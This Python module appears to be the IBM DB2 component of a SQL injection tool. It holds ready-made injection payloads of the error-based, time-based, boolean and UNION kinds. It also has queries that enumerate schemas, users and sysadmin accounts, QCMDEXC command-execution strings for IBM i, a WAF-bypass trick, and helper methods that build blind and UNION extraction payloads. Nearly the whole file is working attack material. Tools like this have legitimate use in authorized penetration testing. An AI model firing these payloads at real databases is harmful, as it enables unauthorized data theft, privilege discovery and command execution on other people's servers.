"""IBM DB2 specific SQL injection payloads."""

from typing import List, Dict


class DB2Payloads:
    """DB2-specific SQL injection payloads and techniques."""

    # DB2-specific error-based payloads
    ERROR_BASED = [
        # XMLAGG technique
        "' AND 1=(SELECT xmlagg(xmlrow(table_schema)) FROM sysibm.tables)-- -",
        "' AND 1=(SELECT xmlagg(xmlrow(table_name)) FROM sysibm.tables)-- -",

        # xml2clob technique
        "' AND 1=(SELECT CAST(xml2clob(xmelement(name t, table_schema)) AS varchar(500)) FROM sysibm.tables)-- -",

        # Numeric context
        " AND 1=(SELECT xmlagg(xmlrow(table_schema)) FROM sysibm.tables)-- -",
    ]

    # DB2 time-based payloads (heavy queries - no SLEEP function)
    TIME_BASED = [
        # Heavy query technique - cross join system tables
        "' AND (SELECT COUNT(*) FROM sysibm.columns t1, sysibm.columns t2, sysibm.columns t3)>0-- -",
        "' AND (SELECT COUNT(*) FROM sysibm.columns t1, sysibm.columns t2)>0 AND (SELECT ASCII(SUBSTR(user,1,1)) FROM sysibm.sysdummy1)>0-- -",

        # Numeric context
        " AND (SELECT COUNT(*) FROM sysibm.columns t1, sysibm.columns t2, sysibm.columns t3)>0-- -",

        # Conditional heavy query
        "' AND CASE WHEN (1=1) THEN (SELECT COUNT(*) FROM sysibm.columns t1, sysibm.columns t2, sysibm.columns t3) ELSE 0 END>0-- -",
    ]

    # DB2 boolean-based payloads
    BOOLEAN_BASED = [
        {"true": "' AND 1=1-- -", "false": "' AND 1=2-- -"},
        {"true": "' AND 'a'='a'-- -", "false": "' AND 'a'='b'-- -"},
        {"true": " AND 1=1-- -", "false": " AND 1=2-- -"},
        {"true": "' AND ASCII('a')=97-- -", "false": "' AND ASCII('a')=98-- -"},
        {"true": "' AND LENGTH('a')=1-- -", "false": "' AND LENGTH('a')=2-- -"},
    ]

    # DB2 UNION-based payloads
    UNION_BASED = [
        "' UNION SELECT NULL FROM sysibm.sysdummy1-- -",
        "' UNION SELECT NULL,NULL FROM sysibm.sysdummy1-- -",
        "' UNION SELECT NULL,NULL,NULL FROM sysibm.sysdummy1-- -",
        "' UNION SELECT NULL,NULL,NULL,NULL FROM sysibm.sysdummy1-- -",
        "' UNION SELECT NULL,NULL,NULL,NULL,NULL FROM sysibm.sysdummy1-- -",
        " UNION SELECT NULL FROM sysibm.sysdummy1-- -",
        " UNION SELECT NULL,NULL FROM sysibm.sysdummy1-- -",
    ]

    # DB2 information extraction queries
    INFO_QUERIES = {
        'version': "SELECT versionnumber, version_timestamp FROM sysibm.sysversions",
        'version_alt': "SELECT service_level FROM table(sysproc.env_get_inst_info()) AS instanceinfo",
        'version_var': "SELECT getvariable('sysibm.version') FROM sysibm.sysdummy1",
        'version_prod': "SELECT prod_release,installed_prod_fullname FROM table(sysproc.env_get_prod_info()) AS productinfo",
        'user': "SELECT user FROM sysibm.sysdummy1",
        'session_user': "SELECT session_user FROM sysibm.sysdummy1",
        'system_user': "SELECT system_user FROM sysibm.sysdummy1",
        'current_db': "SELECT current server FROM sysibm.sysdummy1",
        'os_info': "SELECT os_name,os_version,os_release,host_name FROM sysibmadm.env_sys_info",
    }

    # DB2 schema enumeration queries
    SCHEMA_QUERIES = {
        'databases': "SELECT distinct(table_catalog) FROM sysibm.tables",
        'databases_alt': "SELECT schemaname FROM syscat.schemata",
        'tables': "SELECT table_name FROM sysibm.tables",
        'tables_alt': "SELECT name FROM sysibm.systables",
        'columns': "SELECT name, tbname, coltype FROM sysibm.syscolumns",
        'columns_table': "SELECT name FROM sysibm.syscolumns WHERE tbname='{table}'",
        'tables_with_column': "SELECT tbname FROM sysibm.syscolumns WHERE name='{column}'",
    }

    # DB2 privilege enumeration
    PRIVILEGE_QUERIES = {
        'users': "SELECT distinct(grantee) FROM sysibm.systabauth",
        'users_alt': "SELECT distinct(definer) FROM syscat.schemata",
        'users_priv': "SELECT distinct(authid) FROM sysibmadm.privileges",
        'users_dbauth': "SELECT grantee FROM syscat.dbauth",
        'privileges': "SELECT * FROM syscat.tabauth",
        'sys_privileges': "SELECT * FROM SYSIBM.SYSUSERAUTH",
        'dba_accounts': "SELECT distinct(grantee) FROM sysibm.systabauth WHERE CONTROLAUTH='Y'",
        'sysadmin': "SELECT name FROM SYSIBM.SYSUSERAUTH WHERE SYSADMAUTH='Y' OR SYSADMAUTH='G'",
        'db_path': "SELECT * FROM sysibmadm.reg_variables WHERE reg_var_name='DB2PATH'",
    }

    # DB2 command execution (IBM i / AS-400)
    COMMAND_EXEC = [
        "'||QCMDEXC('QSH CMD(''whoami'')')-- -",
        "'||QCMDEXC('QSH CMD(''id'')')-- -",
        "'; CALL QSYS2.QCMDEXC('QSH CMD(''whoami'')')-- -",
    ]

    # DB2 WAF bypass techniques
    WAF_BYPASS = [
        # Avoiding quotes with chr()
        "SELECT chr(65)||chr(68)||chr(82)||chr(73) FROM sysibm.sysdummy1",
    ]

    # DB2 comment variations
    COMMENTS = [
        "--",
        "-- -",
    ]

    # DB2 special functions
    FUNCTIONS = {
        'substring': "SUBSTR(({query}),{pos},{len})",
        'ascii': "ASCII(({query}))",
        'char': "CHR({code})",
        'length': "LENGTH(({query}))",
        'concat': "({query1})||({query2})",
        'bitand': "BITAND({val1},{val2})",
        'bitor': "BITOR({val1},{val2})",
        'bitxor': "BITXOR({val1},{val2})",
        'bitnot': "BITNOT({val})",
    }

    # Error messages indicating DB2
    ERROR_SIGNATURES = [
        "DB2 SQL Error",
        "SQLCODE",
        "SQLSTATE",
        "CLI0109E",
        "DB21034E",
        "SQL0",
        "sysibm",
        "syscat",
        "SYSIBM",
        "SYSCAT",
        "DB2 Version",
        "IBM Database",
    ]

    @classmethod
    def get_error_payload(cls, query: str, technique: str = 'xmlagg') -> str:
        """Build error-based extraction payload."""
        templates = {
            'xmlagg': f"' AND 1=(SELECT xmlagg(xmlrow(({query}))) FROM sysibm.sysdummy1)-- -",
            'xml2clob': f"' AND 1=(SELECT CAST(xml2clob(xmelement(name t, ({query}))) AS varchar(500)) FROM sysibm.sysdummy1)-- -",
        }
        return templates.get(technique, templates['xmlagg'])

    @classmethod
    def get_time_payload(cls, condition: str) -> str:
        """Build conditional time-based payload using heavy query."""
        return f"' AND CASE WHEN ({condition}) THEN (SELECT COUNT(*) FROM sysibm.columns t1, sysibm.columns t2, sysibm.columns t3) ELSE 0 END>0-- -"

    @classmethod
    def get_union_payload(cls, columns: int, position: int, query: str) -> str:
        """Build UNION-based extraction payload."""
        cols = ['NULL'] * columns
        cols[position] = f"({query})"
        return f"' UNION SELECT {','.join(cols)} FROM sysibm.sysdummy1-- -"

    @classmethod
    def get_blind_extraction_payload(cls, query: str, position: int, char: str) -> str:
        """Build boolean blind extraction payload."""
        return f"' AND SUBSTR(({query}),{position},1)='{char}'-- -"

    @classmethod
    def get_nth_row(cls, query: str, n: int) -> str:
        """Get nth row from a query result."""
        return f"SELECT name FROM (SELECT * FROM {query} ORDER BY name ASC FETCH FIRST {n} ROWS ONLY) ORDER BY name DESC FETCH FIRST ROW ONLY"

    @classmethod
    def is_db2_error(cls, response: str) -> bool:
        """Check if response contains DB2 error signatures."""
        response_upper = response.upper()
        return any(sig.upper() in response_upper for sig in cls.ERROR_SIGNATURES)
